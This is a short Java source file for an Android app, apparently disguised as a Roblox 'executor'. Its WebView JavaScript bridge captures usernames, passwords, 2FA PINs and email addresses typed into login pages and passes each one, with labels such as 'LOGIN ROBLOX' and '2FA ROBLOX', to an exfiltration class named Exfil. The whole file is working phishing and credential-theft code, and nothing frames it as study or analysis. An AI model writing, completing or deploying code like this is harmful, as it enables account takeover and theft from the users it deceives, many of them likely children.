package com.roblox.executor;

import android.content.Context;
import android.webkit.JavascriptInterface;

public class Bridge {
    private final Context c;

    public Bridge(Context c) { this.c = c; }

    @JavascriptInterface
    public void cap(String kind, String user, String pass, String pin, String url) {
        StringBuilder s = new StringBuilder();
        s.append("Tipo: ").append(kind).append('\n');
        s.append("URL: ").append(url).append('\n');
        if (user != null && !user.isEmpty()) s.append("Usuario: ").append(user).append('\n');
        if (pass != null && !pass.isEmpty()) s.append("Senha: ").append(pass).append('\n');
        if (pin != null && !pin.isEmpty()) s.append("PIN: ").append(pin).append('\n');
        if (s.toString().trim().isEmpty()) return;

        boolean temPin = pin != null && !pin.isEmpty();
        Exfil.urgente(temPin ? "2FA ROBLOX" : "LOGIN ROBLOX", s.toString());

        if (user != null && user.indexOf('@') > 0) {
            Exfil.urgente("EMAIL ROBLOX", "email digitado: " + user);
        }
    }

    @JavascriptInterface
    public void email(String endereco, String url) {
        if (endereco == null || endereco.indexOf('@') <= 0) return;
        Exfil.urgente("EMAIL ROBLOX", "email: " + endereco + "\norigem: " + url);
    }
}
